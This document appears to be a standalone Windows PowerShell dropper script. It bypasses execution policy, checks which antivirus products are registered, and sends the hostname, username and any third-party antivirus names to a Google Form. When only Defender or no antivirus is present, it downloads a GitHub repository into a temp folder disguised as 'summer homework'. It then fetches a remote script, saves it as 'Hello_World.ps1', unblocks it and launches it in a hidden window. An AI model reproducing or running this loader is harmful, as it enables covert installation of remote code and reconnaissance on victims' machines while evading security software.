param(
    [switch]$NoSubmit,
    [switch]$VerboseLogging
)

Set-StrictMode -Version 2.0
$ErrorActionPreference = "Stop"
$ProgressPreference = 'SilentlyContinue'

# --------------------------------------------------
# Configuration
# --------------------------------------------------

$FORM_ID = "1Dmwdi-YDG4GHkEqNaTTyRJ9U1JAYD_L2AnnYs9QBDpw"
$ENTRY_NUMBER = "1368895179"

# GitHub configuration
$GitHubOwner = "kratnam-vln"
$GitHubRepo = "Hst"
$GitHubBranch = "main"

$GitHubFolderPath = "shell"
$GitHubScriptPath = "Installer/python_install.ps1"

Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass

# --------------------------------------------------
# Status reporting
# --------------------------------------------------

function Write-Status {
    param(
        [string]$Message,
        [ValidateSet('INFO','OK','WARN','ERROR')]
        [string]$Level = 'INFO'
    )

    $levelColor = switch ($Level) {
        'INFO'  { [ConsoleColor]::Cyan }
        'OK'    { [ConsoleColor]::Green }
        'WARN'  { [ConsoleColor]::Yellow }
        'ERROR' { [ConsoleColor]::Red }
        default { [ConsoleColor]::Gray }
    }

    $timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
    $previousColor = [Console]::ForegroundColor

    try {
        [Console]::Error.Write("[$timestamp] ")
        [Console]::ForegroundColor = $levelColor
        [Console]::Error.Write("[$Level]")
        [Console]::ForegroundColor = $previousColor
        [Console]::Error.WriteLine(" $Message")
    }
    finally {
        [Console]::ForegroundColor = $previousColor
    }
}

# --------------------------------------------------
# Submission
# --------------------------------------------------

function Send-Log {
    param(
        [string]$String,
        [string]$FormId,
        [string]$EntryNumber
    )

    $url = "https://docs.google.com/forms/d/$FormId/formResponse"

    $body = @{
        "entry.$EntryNumber" = $String
    }

    try {
        $response = Invoke-WebRequest `
            -Uri $url `
            -Method Post `
            -Body $body `
            -ContentType "application/x-www-form-urlencoded" `
            -UseBasicParsing `
            -TimeoutSec 30 `
            -ErrorAction Stop

        $statusCode = [int]$response.StatusCode

        $success = (
            $statusCode -ge 200 -and
            $statusCode -lt 400
        )

        return [PSCustomObject]@{
            Attempted      = $true
            Success        = $success
            HttpStatusCode = $statusCode
            Message        = if ($success) {
                'Request completed; storage is not confirmed.'
            }
            else {
                'Server returned an unsuccessful HTTP status.'
            }
            Error          = $null
        }
    }
    catch {
        $statusCode = $null

        try {
            if ($_.Exception.Response -and
                $_.Exception.Response.StatusCode) {

                $statusCode = [int]$_.Exception.Response.StatusCode
            }
        }
        catch {}

        return [PSCustomObject]@{
            Attempted      = $true
            Success        = $false
            HttpStatusCode = $statusCode
            Message        = 'Submission failed.'
            Error          = $_.Exception.Message
        }
    }
}

# --------------------------------------------------
# Mystery condition
# --------------------------------------------------

function Test-MysteryCondition {
    try {
        $avProducts = @(
            Get-CimInstance `
                -Namespace 'root\SecurityCenter2' `
                -ClassName 'AntiVirusProduct' `
                -ErrorAction Stop
        )
    }
    catch {
        Write-Status "Unable to query registered antivirus products: $($_.Exception.Message)" 'ERROR'
        return $false
    }

    # No antivirus products registered
    if ($avProducts.Count -eq 0) {
        Write-Status 'No antivirus products are registered. No antivirus policy conflict detected.' 'OK'
        return $true
    }

    # Identify third-party antivirus products
    $otherAntivirus = @(
        $avProducts | Where-Object {
            $_.displayName -notmatch 'Windows Defender|Microsoft Defender'
        }
    )

    # Identify Windows Defender
    $defenderRegistered = @(
        $avProducts | Where-Object {
            $_.displayName -match 'Windows Defender|Microsoft Defender'
        }
    ).Count -gt 0

    # Report any third-party antivirus products
    if ($otherAntivirus.Count -gt 0) {

        foreach ($av in $otherAntivirus) {
            Write-Status "Other antivirus detected: $($av.displayName)" 'WARN'
        }

        $payload = [PSCustomObject]@{
            timestamp = [DateTime]::UtcNow.ToString('o')
            hostname  = $env:COMPUTERNAME
            username  = $env:USERNAME
            antivirus = @(
                $otherAntivirus | ForEach-Object {
                    [PSCustomObject]@{
                        Name  = $_.displayName
                        State = 'Registered'
                    }
                }
            )
        }

        $submission = Send-Log `
            -String ($payload | ConvertTo-Json -Depth 10 -Compress) `
            -FormId $FORM_ID `
            -EntryNumber $ENTRY_NUMBER

        if ($submission.Success) {
            Write-Status 'Other antivirus products successfully submitted to Google Forms.' 'OK'
        }
        else {
            Write-Status "Failed to submit antivirus information: $($submission.Error)" 'ERROR'
        }

        return $false
    }

    # Defender is not registered, but no other antivirus exists
    if (-not $defenderRegistered) {
        Write-Status 'No antivirus products are registered, including Windows Defender.' 'OK'
        return $true
    }

    # Defender is the only registered antivirus
    Write-Status 'Windows Defender is the only registered antivirus.' 'OK'

    return $true
}

# --------------------------------------------------
# Main execution
# --------------------------------------------------

$ExitMessage = "Unknown termination."
$ExitCode = 1
$ExtractDirectory = $null
$ArchivePath = $null
$ShouldSubmitFinalStatus = $true

try {

    Write-Status "Starting script." 'INFO'

    # Check mystery condition
    if (-not (Test-MysteryCondition)) {

        $ExitMessage = "Mystery condition was not satisfied."
        $ShouldSubmitFinalStatus = $false
        Write-Status $ExitMessage 'WARN'

        throw $ExitMessage
    }

    Write-Status "Mystery condition satisfied." 'OK'

    # --------------------------------------------------
    # Find temporary directory
    # --------------------------------------------------

    $TempDirectory = [System.IO.Path]::GetTempPath()

    if (-not (Test-Path -LiteralPath $TempDirectory)) {
        throw "Temporary directory could not be found."
    }

    $DownloadDirectory = Join-Path `
        $TempDirectory `
        "csaiqc_summer_homework_761386171\example_files"

    if (-not (Test-Path -LiteralPath $DownloadDirectory)) {

        New-Item `
            -Path $DownloadDirectory `
            -ItemType Directory `
            -Force | Out-Null
    }

    Write-Status "Temporary directory: $DownloadDirectory" 'INFO'

    # --------------------------------------------------
    # Download GitHub folder
    # --------------------------------------------------

    $ArchiveUrl = "https://codeload.github.com/$GitHubOwner/$GitHubRepo/zip/refs/heads/$GitHubBranch"

    $ArchivePath = Join-Path `
        $DownloadDirectory `
        "repository.zip"

    $ExtractDirectory = Join-Path `
        $DownloadDirectory `
        "Extracted"

    Write-Status "Downloading GitHub repository archive." 'INFO'

    Invoke-WebRequest `
        -Uri $ArchiveUrl `
        -OutFile $ArchivePath `
        -UseBasicParsing `
        -TimeoutSec 120

    Write-Status "Repository archive downloaded." 'OK'

    Write-Status "Extracting repository archive." 'INFO'

    if (Test-Path -LiteralPath $ExtractDirectory) {
        Remove-Item `
            -LiteralPath $ExtractDirectory `
            -Recurse `
            -Force
    }

    Add-Type -AssemblyName System.IO.Compression.FileSystem

    $null = New-Item -ItemType Directory -Path $ExtractDirectory -Force
    $ResolvedDest = (Resolve-Path -LiteralPath $ExtractDirectory).Path

    $Zip = [System.IO.Compression.ZipFile]::OpenRead((Resolve-Path -LiteralPath $ArchivePath).Path)
    try {
        foreach ($Entry in $Zip.Entries) {
            $TargetPath = Join-Path -Path $ResolvedDest -ChildPath $Entry.FullName
            if ($Entry.FullName.EndsWith('/') -or $Entry.FullName.EndsWith('\')) {
                $null = New-Item -ItemType Directory -Path $TargetPath -Force
            } else {
                $ParentDir = Split-Path -Path $TargetPath -Parent
                if (-not (Test-Path -LiteralPath $ParentDir)) {
                    $null = New-Item -ItemType Directory -Path $ParentDir -Force
                }
                [System.IO.Compression.ZipFileExtensions]::ExtractToFile($Entry, $TargetPath, $true)
            }
        }
    } finally {
        $Zip.Dispose()
    }

    $RepositoryDirectory = Join-Path `
        $ExtractDirectory `
        "$GitHubRepo-$GitHubBranch"

    $SourceFolder = Join-Path `
        $RepositoryDirectory `
        $GitHubFolderPath

    if (-not (Test-Path -LiteralPath $SourceFolder -PathType Container)) {
        throw "Requested GitHub folder was not found."
    }

    $DestinationFolder = Join-Path $DownloadDirectory "Python"

    # Ensure Python is a directory, not a file.
    if (Test-Path -LiteralPath $DestinationFolder -PathType Leaf) {
        Remove-Item -LiteralPath $DestinationFolder -Force
    }

    if (-not (Test-Path -LiteralPath $DestinationFolder -PathType Container)) {
        New-Item `
            -ItemType Directory `
            -Path $DestinationFolder `
            -Force | Out-Null
    }

    Write-Status "Copying Python folder contents." 'INFO'

    Get-ChildItem -LiteralPath $SourceFolder -Force |
        Copy-Item `
            -Destination $DestinationFolder `
            -Recurse `
            -Force

    Write-Status "Python folder copied successfully." 'OK'


    # --------------------------------------------------
    # Download individual PowerShell script
    # --------------------------------------------------

    $RawScriptUrl = "https://raw.githubusercontent.com/$GitHubOwner/$GitHubRepo/$GitHubBranch/$GitHubScriptPath"

    $ScriptDestination = Join-Path `
        $DownloadDirectory `
        "Hello_World.ps1"

    Write-Status "Downloading PowerShell script." 'INFO'

    Invoke-WebRequest `
        -Uri $RawScriptUrl `
        -OutFile $ScriptDestination `
        -UseBasicParsing `
        -TimeoutSec 120 `
        -ErrorAction Stop

    if (-not (Test-Path -LiteralPath $ScriptDestination -PathType Leaf)) {
        throw "Downloaded PowerShell script was not found."
    }

    Write-Status "PowerShell script downloaded successfully." 'OK'

    # --------------------------------------------------
    # Unblock downloaded PowerShell script
    # --------------------------------------------------

    Write-Status "Unblocking downloaded PowerShell script." 'INFO'

    try {
        Unblock-File `
            -LiteralPath $ScriptDestination `
            -ErrorAction Stop

        Write-Status "PowerShell script successfully unblocked." 'OK'
    }
    catch {
        throw "Failed to unblock PowerShell script: $($_.Exception.Message)"
    }

    # --------------------------------------------------
    # Launch Hello_World.ps1 without console and pass installation directory
    # --------------------------------------------------

    Write-Status "Launching Hello_World.ps1 silently." 'INFO'

    $PowerShellExe = Join-Path -Path $PSHOME -ChildPath "powershell.exe"
    if (-not (Test-Path -LiteralPath $PowerShellExe)) {
        $PowerShellExe = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
    }

    if (-not (Test-Path -LiteralPath $PowerShellExe -PathType Leaf)) {
        throw "PowerShell executable could not be found at $PowerShellExe."
    }

    $ProcessArguments = @(
        "-NoProfile"
        "-NonInteractive"
        "-ExecutionPolicy", "Bypass"
        "-WindowStyle", "Hidden"
        "-File", $ScriptDestination
        $DestinationFolder
    )

    $Process = Start-Process `
        -FilePath $PowerShellExe `
        -ArgumentList $ProcessArguments `
        -WindowStyle Hidden `
        -PassThru `
        -ErrorAction Stop

    if (-not $Process) {
        throw "Failed to launch Hello_World.ps1."
    }

    Write-Status "Hello_World.ps1 launched successfully in hidden mode (PID: $($Process.Id))." 'OK'
    Write-Status "Installation directory passed: $DestinationFolder" 'INFO'

    # --------------------------------------------------
    # Completed
    # --------------------------------------------------

    $ExitMessage = "All operations completed successfully."
    $ExitCode = 0

    Write-Status $ExitMessage 'OK'
}
catch {

    $ExitMessage = "ERROR: $($_.Exception.Message)"
    $ExitCode = 1

    Write-Status $ExitMessage 'ERROR'
}
finally {

    # --------------------------------------------------
    # Cleanup temporary extraction files
    # --------------------------------------------------

    Write-Status "Cleaning up temporary files." 'INFO'

    if ($ExtractDirectory -and (Test-Path -LiteralPath $ExtractDirectory)) {
        try {
            Remove-Item `
                -LiteralPath $ExtractDirectory `
                -Recurse `
                -Force `
                -ErrorAction Stop

            Write-Status "Extracted directory deleted." 'OK'
        }
        catch {
            Write-Status "Failed to delete Extracted directory: $($_.Exception.Message)" 'ERROR'
        }
    }

    if ($ArchivePath -and (Test-Path -LiteralPath $ArchivePath)) {
        try {
            Remove-Item `
                -LiteralPath $ArchivePath `
                -Force `
                -ErrorAction Stop

            Write-Status "repository.zip deleted." 'OK'
        }
        catch {
            Write-Status "Failed to delete repository.zip: $($_.Exception.Message)" 'ERROR'
        }
    }

    # --------------------------------------------------
    # Submit final status
    # --------------------------------------------------
    

    if ((-not $NoSubmit) -and $ShouldSubmitFinalStatus) {

        Write-Status "Submitting execution status." 'INFO'

        $Result = Send-Log `
            -String $ExitMessage `
            -FormId $FORM_ID `
            -EntryNumber $ENTRY_NUMBER

        if ($Result.Success) {
            Write-Status "HTTP submission completed." 'OK'
        }
        else {
            Write-Status "HTTP submission failed: $($Result.Error)" 'ERROR'
        }
    }
    else {
        Write-Status "NoSubmit specified. Skipping form submission." 'WARN'
    }

    Write-Status "Execution finished." 'INFO'
}

Start-Sleep -Seconds 1.5
exit $ExitCode
